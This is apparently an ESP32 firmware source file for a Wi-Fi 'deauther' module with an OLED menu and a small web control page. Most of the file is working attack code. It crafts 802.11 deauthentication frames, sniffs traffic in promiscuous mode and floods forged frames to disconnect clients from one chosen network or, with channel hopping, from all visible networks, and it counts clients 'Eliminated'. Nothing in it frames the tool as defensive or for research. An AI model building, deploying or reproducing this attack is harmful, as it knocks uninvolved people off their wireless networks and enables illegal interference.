#include "deauther.h"
#include "utils.h"
#include "icons.h"
#include "menu.h"
#include "config.h"
#include "pins.h"
#include <U8g2lib.h>
#include <WiFi.h>
#include <esp_wifi.h>
#include <WebServer.h>

extern U8G2_SSD1306_128X64_NONAME_F_HW_I2C u8g2;
extern WebServer webServer;

// =================================================
// DEAUTHER STRUCTURES
// =================================================
typedef struct {
  uint8_t frame_control[2] = { 0xC0, 0x00 };
  uint8_t duration[2];
  uint8_t station[6];
  uint8_t sender[6];
  uint8_t access_point[6];
  uint8_t fragment_sequence[2] = { 0xF0, 0xFF };
  uint16_t reason;
} deauth_frame_t;

typedef struct {
  uint16_t frame_ctrl;
  uint16_t duration;
  uint8_t dest[6];
  uint8_t src[6];
  uint8_t bssid[6];
  uint16_t sequence_ctrl;
  uint8_t addr4[6];
} mac_hdr_t;

typedef struct {
  mac_hdr_t hdr;
  uint8_t payload[0];
} wifi_packet_t;

const wifi_promiscuous_filter_t deauth_filter = {
  .filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT | WIFI_PROMIS_FILTER_MASK_DATA
};

// =================================================
// GLOBAL VARIABLES
// =================================================
//extern "C" int ieee80211_raw_frame_sanity_check(int32_t arg, int32_t arg2, int32_t arg3) {
  //return 0;
//}

// WiFi scan results
String deauthSSID[DEAUTHER_MAX_NETWORKS];
String deauthBSSID[DEAUTHER_MAX_NETWORKS];
int deauthChannels[DEAUTHER_MAX_NETWORKS];
int deauthRSSI[DEAUTHER_MAX_NETWORKS];
int deauthWifiCount = 0;
int deauthSelectedNetwork = 0;

// Deauth state
deauth_frame_t deauth_frame;
int deauth_type = 0;
int deauth_eliminated = 0;
int deauth_curr_channel = 1;
bool deauth_active = false;
bool deauth_isScanning = false;

// UI state
enum DeauthScreen {
  DEAUTH_MAIN,
  DEAUTH_WIFI,
  DEAUTH_WIFI_LIST,
  DEAUTH_DEAUTH,
  DEAUTH_DEAUTH_ALL,
  DEAUTH_STATUS,
  DEAUTH_SETTINGS
};

DeauthScreen deauth_currentScreen = DEAUTH_MAIN;
DeauthScreen deauth_lastScreen = DEAUTH_MAIN;
int deauth_cursor = 0;
int deauth_scrollTop = 0;
#define DEAUTH_VISIBLE_ITEMS 5

// Web server
WebServer deauthServer(DEAUTHER_WEB_PORT);

// =================================================
// FORWARD DECLARATIONS
// =================================================
void drawDeauthMenu(const char* title, const char* items[], int count);
void goDeauthScreen(DeauthScreen s);
void backDeauthScreen();
void scanDeauthNetworks();
void startDeauth(int wifi_number, int attack_type, uint16_t reason);
void stopDeauth();
void deauthSniffer(void *buf, wifi_promiscuous_pkt_type_t type);

// =================================================
// UI HELPERS
// =================================================
void drawDeauthMenu(const char* title, const char* items[], int count) {
    u8g2.clearBuffer();
    u8g2.setFont(u8g2_font_6x10_tf);
    
    // Draw title
    u8g2.drawBox(0, 0, 128, 12);
    u8g2.setDrawColor(0);
    u8g2.drawXBMP(2, 1, 10, 10, icon_wifi);
    u8g2.drawStr(15, 9, title);
    u8g2.setDrawColor(1);
    u8g2.drawLine(0, 12, 128, 12);
    
    // Adjust scroll
    if(deauth_cursor < deauth_scrollTop) deauth_scrollTop = deauth_cursor;
    if(deauth_cursor >= deauth_scrollTop + DEAUTH_VISIBLE_ITEMS) {
        deauth_scrollTop = deauth_cursor - DEAUTH_VISIBLE_ITEMS + 1;
    }
    
    // Draw items
    for(int i = 0; i < DEAUTH_VISIBLE_ITEMS; i++) {
        int itemIndex = deauth_scrollTop + i;
        if(itemIndex >= count) break;
        int y = 16 + i * 9;
        
        if(itemIndex == deauth_cursor) {
            u8g2.setDrawColor(0);
            u8g2.drawBox(0, y - 1, 128, 10);
            u8g2.setDrawColor(1);
            u8g2.setCursor(3, y + 1);
            u8g2.print(">");
            u8g2.setCursor(12, y + 1);
            u8g2.print(items[itemIndex]);
        } else {
            u8g2.setCursor(3, y + 1);
            u8g2.print(" ");
            u8g2.setCursor(12, y + 1);
            u8g2.print(items[itemIndex]);
        }
    }
    
    // Scroll indicators
    if(deauth_scrollTop > 0) {
        u8g2.setCursor(120, 15);
        u8g2.print("^");
    }
    if(deauth_scrollTop + DEAUTH_VISIBLE_ITEMS < count) {
        u8g2.setCursor(120, 60);
        u8g2.print("v");
    }
    
    u8g2.sendBuffer();
}

void goDeauthScreen(DeauthScreen s) {
    deauth_lastScreen = deauth_currentScreen;
    deauth_currentScreen = s;
    deauth_cursor = 0;
    deauth_scrollTop = 0;
}

void backDeauthScreen() {
    deauth_currentScreen = deauth_lastScreen;
    deauth_cursor = 0;
    deauth_scrollTop = 0;
}

void showDeauthPopup(const char* message, int duration = 1000) {
    u8g2.clearBuffer();
    u8g2.setFont(u8g2_font_6x10_tr);
    CenteredStr(30, message);
    u8g2.sendBuffer();
    delay(duration);
}

// =================================================
// WIFI SCAN
// =================================================
void scanDeauthNetworks() {
    deauth_isScanning = true;
    
    u8g2.clearBuffer();
    u8g2.setFont(u8g2_font_6x10_tr);
    CenteredStr(30, "Scanning WiFi...");
    u8g2.sendBuffer();
    
    WiFi.scanDelete();
    deauthWifiCount = WiFi.scanNetworks();
    if(deauthWifiCount > DEAUTHER_MAX_NETWORKS) deauthWifiCount = DEAUTHER_MAX_NETWORKS;
    
    for(int i = 0; i < deauthWifiCount; i++) {
        deauthSSID[i] = WiFi.SSID(i);
        if(deauthSSID[i].length() == 0) deauthSSID[i] = "Hidden Network";
        deauthBSSID[i] = WiFi.BSSIDstr(i);
        deauthChannels[i] = WiFi.channel(i);
        deauthRSSI[i] = WiFi.RSSI(i);
    }
    
    deauth_isScanning = false;
    deauthSelectedNetwork = 0;
}

// =================================================
// SNIFFER CALLBACK
// =================================================
void IRAM_ATTR deauthSniffer(void *buf, wifi_promiscuous_pkt_type_t type) {
    const wifi_promiscuous_pkt_t *raw_packet = (wifi_promiscuous_pkt_t *)buf;
    const wifi_packet_t *packet = (wifi_packet_t *)raw_packet->payload;
    const mac_hdr_t *mac_header = &packet->hdr;

    const uint16_t packet_length = raw_packet->rx_ctrl.sig_len - sizeof(mac_hdr_t);
    if (packet_length < 0) return;

    if (deauth_type == 0) { // SINGLE
        if (memcmp(mac_header->dest, deauth_frame.sender, 6) == 0) {
            memcpy(deauth_frame.station, mac_header->src, 6);
            for (int i = 0; i < DEAUTHER_NUM_FRAMES; i++) {
                esp_wifi_80211_tx(WIFI_IF_AP, &deauth_frame, sizeof(deauth_frame), false);
            }
            deauth_eliminated++;
        }
    } else { // ALL
        if ((memcmp(mac_header->dest, mac_header->bssid, 6) == 0) && 
            (memcmp(mac_header->dest, "\xFF\xFF\xFF\xFF\xFF\xFF", 6) != 0)) {
            memcpy(deauth_frame.station, mac_header->src, 6);
            memcpy(deauth_frame.access_point, mac_header->dest, 6);
            memcpy(deauth_frame.sender, mac_header->dest, 6);
            for (int i = 0; i < DEAUTHER_NUM_FRAMES; i++) {
                esp_wifi_80211_tx(WIFI_IF_STA, &deauth_frame, sizeof(deauth_frame), false);
            }
        }
    }
}

// =================================================
// DEAUTH CONTROL
// =================================================
void startDeauth(int wifi_number, int attack_type, uint16_t reason) {
    deauth_eliminated = 0;
    deauth_type = attack_type;
    deauth_frame.reason = reason;

    if (deauth_type == 0 && wifi_number < deauthWifiCount) {
        WiFi.softAP(DEAUTHER_AP_SSID, DEAUTHER_AP_PASS, deauthChannels[wifi_number]);
        memcpy(deauth_frame.access_point, WiFi.BSSID(wifi_number), 6);
        memcpy(deauth_frame.sender, WiFi.BSSID(wifi_number), 6);
    } else {
        WiFi.softAPdisconnect();
        WiFi.mode(WIFI_MODE_STA);
    }

    esp_wifi_set_promiscuous(true);
    esp_wifi_set_promiscuous_filter(&deauth_filter);
    esp_wifi_set_promiscuous_rx_cb(&deauthSniffer);
    
    deauth_active = true;
}

void stopDeauth() {
    esp_wifi_set_promiscuous(false);
    deauth_active = false;
    
    // Restore AP mode
    WiFi.mode(WIFI_MODE_AP);
    WiFi.softAP(DEAUTHER_AP_SSID, DEAUTHER_AP_PASS);
}

// =================================================
// SCREEN: MAIN
// =================================================
void screenDeauthMain() {
    const char* items[] = {"WiFi Tools", "Status", "Settings", "< Back"};
    int count = 4;

    drawDeauthMenu("ESP32 Deauther", items, count);

    if(isButtonPressed(BTN_UP)) deauth_cursor = (deauth_cursor - 1 + count) % count;
    if(isButtonPressed(BTN_DOWN)) deauth_cursor = (deauth_cursor + 1) % count;
    if(isButtonPressed(BTN_SELECT)) {
        if(deauth_cursor == 0) goDeauthScreen(DEAUTH_WIFI);
        else if(deauth_cursor == 1) goDeauthScreen(DEAUTH_STATUS);
        else if(deauth_cursor == 2) goDeauthScreen(DEAUTH_SETTINGS);
        else if(deauth_cursor == 3) {
            if(deauth_active) stopDeauth();
            exitModule();
        }
    }
    if(isButtonPressed(BTN_BACK)) {
        if(deauth_active) stopDeauth();
        exitModule();
    }
}

// =================================================
// SCREEN: WIFI TOOLS
// =================================================
void screenDeauthWifi() {
    const char* items[] = {"Scan Networks", "Network List", "Deauth Selected", "Deauth All", "< Back"};
    int count = 5;

    drawDeauthMenu("WiFi Tools", items, count);
    
    if(isButtonPressed(BTN_UP)) deauth_cursor = (deauth_cursor - 1 + count) % count;
    if(isButtonPressed(BTN_DOWN)) deauth_cursor = (deauth_cursor + 1) % count;
    if(isButtonPressed(BTN_SELECT)) {
        if(deauth_cursor == 0) {
            scanDeauthNetworks();
            showDeauthPopup("Scan Complete!", 800);
        } else if(deauth_cursor == 1) {
            goDeauthScreen(DEAUTH_WIFI_LIST);
        } else if(deauth_cursor == 2) {
            if(deauthWifiCount > 0) {
                goDeauthScreen(DEAUTH_DEAUTH);
            } else {
                showDeauthPopup("Scan networks first!", 1000);
            }
        } else if(deauth_cursor == 3) {
            goDeauthScreen(DEAUTH_DEAUTH_ALL);
        } else if(deauth_cursor == 4) {
            backDeauthScreen();
        }
    }
    if(isButtonPressed(BTN_BACK)) backDeauthScreen();
}

// =================================================
// SCREEN: WIFI LIST
// =================================================
void screenDeauthWifiList() {
    if(deauthWifiCount == 0) {
        u8g2.clearBuffer();
        u8g2.setFont(u8g2_font_6x10_tr);
        CenteredStr(25, "No networks found");
        CenteredStr(40, "Press BACK to scan");
        u8g2.sendBuffer();
        if(isButtonPressed(BTN_BACK)) backDeauthScreen();
        return;
    }
    
    // Build display items
    String displayItems[DEAUTHER_MAX_NETWORKS];
    for(int i = 0; i < deauthWifiCount; i++) {
        String text = deauthSSID[i];
        if(text.length() > 18) text = text.substring(0, 15) + "...";
        text += " " + String(deauthRSSI[i]) + "dBm";
        displayItems[i] = text;
    }
    
    const char* items[DEAUTHER_MAX_NETWORKS];
    for(int i = 0; i < deauthWifiCount; i++) {
        items[i] = displayItems[i].c_str();
    }
    
    // Draw menu with network list
    u8g2.clearBuffer();
    u8g2.setFont(u8g2_font_6x10_tf);
    u8g2.drawBox(0, 0, 128, 12);
    u8g2.setDrawColor(0);
    u8g2.drawXBMP(2, 1, 10, 10, icon_wifi);
    u8g2.drawStr(15, 9, "Networks");
    u8g2.setDrawColor(1);
    u8g2.drawLine(0, 12, 128, 12);
    
    // Adjust scroll
    if(deauthSelectedNetwork < deauth_scrollTop) deauth_scrollTop = deauthSelectedNetwork;
    if(deauthSelectedNetwork >= deauth_scrollTop + DEAUTH_VISIBLE_ITEMS) {
        deauth_scrollTop = deauthSelectedNetwork - DEAUTH_VISIBLE_ITEMS + 1;
    }
    
    for(int i = 0; i < DEAUTH_VISIBLE_ITEMS; i++) {
        int itemIndex = deauth_scrollTop + i;
        if(itemIndex >= deauthWifiCount) break;
        int y = 16 + i * 9;
        
        if(itemIndex == deauthSelectedNetwork) {
            u8g2.setDrawColor(0);
            u8g2.drawBox(0, y - 1, 128, 10);
            u8g2.setDrawColor(1);
            u8g2.setCursor(3, y + 1);
            u8g2.print(">");
            u8g2.setCursor(12, y + 1);
            u8g2.print(items[itemIndex]);
        } else {
            u8g2.setCursor(3, y + 1);
            u8g2.print(" ");
            u8g2.setCursor(12, y + 1);
            u8g2.print(items[itemIndex]);
        }
    }
    
    // Info at bottom
    u8g2.setCursor(0, 63);
    u8g2.print(deauthSelectedNetwork + 1);
    u8g2.print("/");
    u8g2.print(deauthWifiCount);
    
    if(deauthSelectedNetwork < deauthWifiCount) {
        u8g2.setCursor(40, 63);
        u8g2.print("CH:");
        u8g2.print(deauthChannels[deauthSelectedNetwork]);
        u8g2.setCursor(80, 63);
        u8g2.print(deauthRSSI[deauthSelectedNetwork]);
        u8g2.print("dB");
    }
    
    u8g2.sendBuffer();
    
    if(isButtonPressed(BTN_UP)) {
        deauthSelectedNetwork = (deauthSelectedNetwork + 1) % deauthWifiCount;
    }
    if(isButtonPressed(BTN_DOWN)) {
        deauthSelectedNetwork = (deauthSelectedNetwork - 1 + deauthWifiCount) % deauthWifiCount;
    }
    if(isButtonPressed(BTN_SELECT)) {
        goDeauthScreen(DEAUTH_DEAUTH);
    }
    if(isButtonPressed(BTN_BACK)) {
        backDeauthScreen();
    }
}

// =================================================
// SCREEN: DEAUTH TARGET
// =================================================
void screenDeauthTarget() {
    if(deauthSelectedNetwork >= deauthWifiCount) {
        goDeauthScreen(DEAUTH_WIFI_LIST);
        return;
    }
    
    const char* items[] = {"Start Deauth", "Change Network", "Cancel"};
    int count = 3;
    
    u8g2.clearBuffer();
    u8g2.setFont(u8g2_font_6x10_tf);
    u8g2.drawBox(0, 0, 128, 12);
    u8g2.setDrawColor(0);
    u8g2.drawXBMP(2, 1, 10, 10, icon_wifi);
    u8g2.drawStr(15, 9, "Deauth Target");
    u8g2.setDrawColor(1);
    u8g2.drawLine(0, 12, 128, 12);
    
    // Target info
    u8g2.setCursor(2, 22);
    String target = deauthSSID[deauthSelectedNetwork];
    if(target.length() > 20) target = target.substring(0, 17) + "...";
    u8g2.print(target);
    
    u8g2.setCursor(2, 32);
    u8g2.print("CH:");
    u8g2.print(deauthChannels[deauthSelectedNetwork]);
    u8g2.print(" RSSI:");
    u8g2.print(deauthRSSI[deauthSelectedNetwork]);
    u8g2.print("dB");
    
    // Options
    for(int i = 0; i < count; i++) {
        int y = 44 + i * 9;
        if(i == deauth_cursor) {
            u8g2.setDrawColor(0);
            u8g2.drawBox(0, y - 1, 128, 10);
            u8g2.setDrawColor(1);
            u8g2.setCursor(3, y + 1);
            u8g2.print(">");
            u8g2.setCursor(12, y + 1);
            u8g2.print(items[i]);
        } else {
            u8g2.setCursor(3, y + 1);
            u8g2.print(" ");
            u8g2.setCursor(12, y + 1);
            u8g2.print(items[i]);
        }
    }
    
    u8g2.sendBuffer();
    
    if(isButtonPressed(BTN_UP)) deauth_cursor = (deauth_cursor - 1 + count) % count;
    if(isButtonPressed(BTN_DOWN)) deauth_cursor = (deauth_cursor + 1) % count;
    if(isButtonPressed(BTN_SELECT)) {
        if(deauth_cursor == 0) {
            startDeauth(deauthSelectedNetwork, 0, 1);
            goDeauthScreen(DEAUTH_STATUS);
        } else if(deauth_cursor == 1) {
            goDeauthScreen(DEAUTH_WIFI_LIST);
        } else if(deauth_cursor == 2) {
            goDeauthScreen(DEAUTH_WIFI);
        }
    }
    if(isButtonPressed(BTN_BACK)) goDeauthScreen(DEAUTH_WIFI);
}

// =================================================
// SCREEN: DEAUTH ALL
// =================================================
void screenDeauthAll() {
    const char* items[] = {"Start Attack", "Cancel"};
    int count = 2;
    
    u8g2.clearBuffer();
    u8g2.setFont(u8g2_font_6x10_tf);
    u8g2.drawBox(0, 0, 128, 12);
    u8g2.setDrawColor(0);
    u8g2.drawXBMP(2, 1, 10, 10, icon_wifi);
    u8g2.drawStr(15, 9, "Deauth ALL");
    u8g2.setDrawColor(1);
    u8g2.drawLine(0, 12, 128, 12);
    
    u8g2.setCursor(2, 22);
    u8g2.print("This will attack ALL");
    u8g2.setCursor(2, 32);
    u8g2.print("visible networks!");
    
    for(int i = 0; i < count; i++) {
        int y = 44 + i * 9;
        if(i == deauth_cursor) {
            u8g2.setDrawColor(0);
            u8g2.drawBox(0, y - 1, 128, 10);
            u8g2.setDrawColor(1);
            u8g2.setCursor(3, y + 1);
            u8g2.print(">");
            u8g2.setCursor(12, y + 1);
            u8g2.print(items[i]);
        } else {
            u8g2.setCursor(3, y + 1);
            u8g2.print(" ");
            u8g2.setCursor(12, y + 1);
            u8g2.print(items[i]);
        }
    }
    
    u8g2.sendBuffer();
    
    if(isButtonPressed(BTN_UP)) deauth_cursor = (deauth_cursor - 1 + count) % count;
    if(isButtonPressed(BTN_DOWN)) deauth_cursor = (deauth_cursor + 1) % count;
    if(isButtonPressed(BTN_SELECT)) {
        if(deauth_cursor == 0) {
            startDeauth(0, 1, 1);
            goDeauthScreen(DEAUTH_STATUS);
        } else {
            goDeauthScreen(DEAUTH_WIFI);
        }
    }
    if(isButtonPressed(BTN_BACK)) goDeauthScreen(DEAUTH_WIFI);
}

// =================================================
// SCREEN: STATUS
// =================================================
void screenDeauthStatus() {
    u8g2.clearBuffer();
    u8g2.setFont(u8g2_font_6x10_tf);
    u8g2.drawBox(0, 0, 128, 12);
    u8g2.setDrawColor(0);
    u8g2.drawXBMP(2, 1, 10, 10, icon_wifi);
    u8g2.drawStr(15, 9, "Deauth Status");
    u8g2.setDrawColor(1);
    u8g2.drawLine(0, 12, 128, 12);
    
    u8g2.setCursor(2, 22);
    if(deauth_type == 0 && deauthSelectedNetwork < deauthWifiCount) {
        u8g2.print("Target: ");
        String target = deauthSSID[deauthSelectedNetwork];
        if(target.length() > 15) target = target.substring(0, 12) + "...";
        u8g2.print(target);
    } else {
        u8g2.print("Target: ALL Networks");
    }
    
    u8g2.setCursor(2, 34);
    u8g2.print("Eliminated: ");
    u8g2.print(deauth_eliminated);
    
    if(deauth_type == 1) {
        u8g2.setCursor(2, 46);
        u8g2.print("Channel: ");
        u8g2.print(deauth_curr_channel);
    }
    
    u8g2.setCursor(2, 58);
    u8g2.print("BACK: Stop");
    
    u8g2.sendBuffer();
    
    if(isButtonPressed(BTN_BACK)) {
        stopDeauth();
        goDeauthScreen(DEAUTH_WIFI);
    }
}

// =================================================
// SCREEN: SETTINGS
// =================================================
void screenDeauthSettings() {
    const char* items[] = {"AP SSID: " DEAUTHER_AP_SSID, "AP Pass: " DEAUTHER_AP_PASS, "Frames: 16", "< Back"};
    int count = 4;

    drawDeauthMenu("Settings", items, count);
    
    if(isButtonPressed(BTN_UP)) deauth_cursor = (deauth_cursor - 1 + count) % count;
    if(isButtonPressed(BTN_DOWN)) deauth_cursor = (deauth_cursor + 1) % count;
    if(isButtonPressed(BTN_SELECT)) {
        if(deauth_cursor == count - 1) backDeauthScreen();
        else {
            showDeauthPopup("Edit not available", 800);
        }
    }
    if(isButtonPressed(BTN_BACK)) backDeauthScreen();
}

// =================================================
// WEB INTERFACE
// =================================================
void startDeauthWebInterface() {
    deauthServer.on("/", []() {
        String html = "<!DOCTYPE html><html><head><meta name='viewport' content='width=device-width,initial-scale=1'>";
        html += "<title>ESP32 Deauther</title><style>";
        html += "body{font-family:Arial;background:#111;color:#0f0;padding:20px}";
        html += ".container{max-width:600px;margin:0 auto;background:#1a1a1a;padding:20px;border-radius:10px}";
        html += "h1{color:#0f0}";
        html += ".status{margin:10px 0;padding:10px;background:#222;border-radius:5px}";
        html += ".value{color:#ff0;font-weight:bold}";
        html += ".danger{color:#f44}";
        html += ".btn{background:#0f0;color:#000;border:none;padding:10px 20px;border-radius:5px;cursor:pointer;margin:5px}";
        html += ".btn-danger{background:#f44;color:#fff}";
        html += "</style></head><body>";
        html += "<div class='container'>";
        html += "<h1>🔓 ESP32 Deauther</h1>";
        html += "<div class='status'><strong>Status:</strong> <span class='value" + String(deauth_active ? "" : " danger") + "'>" + String(deauth_active ? "🟢 ACTIVE" : "🔴 INACTIVE") + "</span></div>";
        html += "<div class='status'><strong>Eliminated:</strong> <span class='value'>" + String(deauth_eliminated) + "</span></div>";
        html += "<div class='status'><strong>Target:</strong> <span class='value'>";
        if(deauth_type == 0 && deauthSelectedNetwork < deauthWifiCount) {
            html += deauthSSID[deauthSelectedNetwork];
        } else {
            html += "ALL Networks";
        }
        html += "</span></div>";
        html += "<div class='status'><strong>AP IP:</strong> <span class='value'>" + WiFi.softAPIP().toString() + "</span></div>";
        html += "<div style='margin-top:15px'>";
        html += "<button class='btn' onclick=\"fetch('/scan').then(()=>location.reload())\">📡 Scan</button>";
        html += "<button class='btn' onclick=\"fetch('/stop').then(()=>location.reload())\">⏹️ Stop</button>";
        html += "</div>";
        html += "</div></body></html>";
        deauthServer.send(200, "text/html", html);
    });
    
    deauthServer.on("/scan", []() {
        scanDeauthNetworks();
        deauthServer.send(200, "text/plain", "Scanning...");
    });
    
    deauthServer.on("/stop", []() {
        stopDeauth();
        deauthServer.send(200, "text/plain", "Stopped");
    });
    
    deauthServer.begin();
}

// =================================================
// SETUP & LOOP
// =================================================
void deautherSetup() {
    // Initialize WiFi in AP mode
    WiFi.mode(WIFI_AP);
    WiFi.softAP(DEAUTHER_AP_SSID, DEAUTHER_AP_PASS);
    
    // Start web interface
    startDeauthWebInterface();
    
    // Initial scan
    scanDeauthNetworks();
    
    // Reset state
    deauth_currentScreen = DEAUTH_MAIN;
    deauth_lastScreen = DEAUTH_MAIN;
    deauth_cursor = 0;
    deauth_scrollTop = 0;
    deauth_active = false;
    
    u8g2.clearBuffer();
    u8g2.setFont(u8g2_font_6x10_tr);
    u8g2.drawXBMP(56, 5, 16, 16, icon_wifi);
    CenteredStr(25, "ESP32 Deauther");
    CenteredStr(40, "WiFi: " DEAUTHER_AP_SSID);
    
    // FIX: Convert String to const char*
   String ipStr = "IP: " + WiFi.softAPIP().toString();
CenteredStr(55, ipStr.c_str());
    
    u8g2.sendBuffer();
    delay(1500);
}

void deautherLoop() {
    // Handle channel cycling for ALL attack
    if(deauth_active && deauth_type == 1) {
        if(deauth_curr_channel > DEAUTHER_CHANNEL_MAX) deauth_curr_channel = 1;
        esp_wifi_set_channel(deauth_curr_channel, WIFI_SECOND_CHAN_NONE);
        deauth_curr_channel++;
    }
    
    // Handle web server
    deauthServer.handleClient();
    
    // Handle screens
    switch(deauth_currentScreen) {
        case DEAUTH_MAIN: screenDeauthMain(); break;
        case DEAUTH_WIFI: screenDeauthWifi(); break;
        case DEAUTH_WIFI_LIST: screenDeauthWifiList(); break;
        case DEAUTH_DEAUTH: screenDeauthTarget(); break;
        case DEAUTH_DEAUTH_ALL: screenDeauthAll(); break;
        case DEAUTH_STATUS: screenDeauthStatus(); break;
        case DEAUTH_SETTINGS: screenDeauthSettings(); break;
    }
    
    delay(20);
}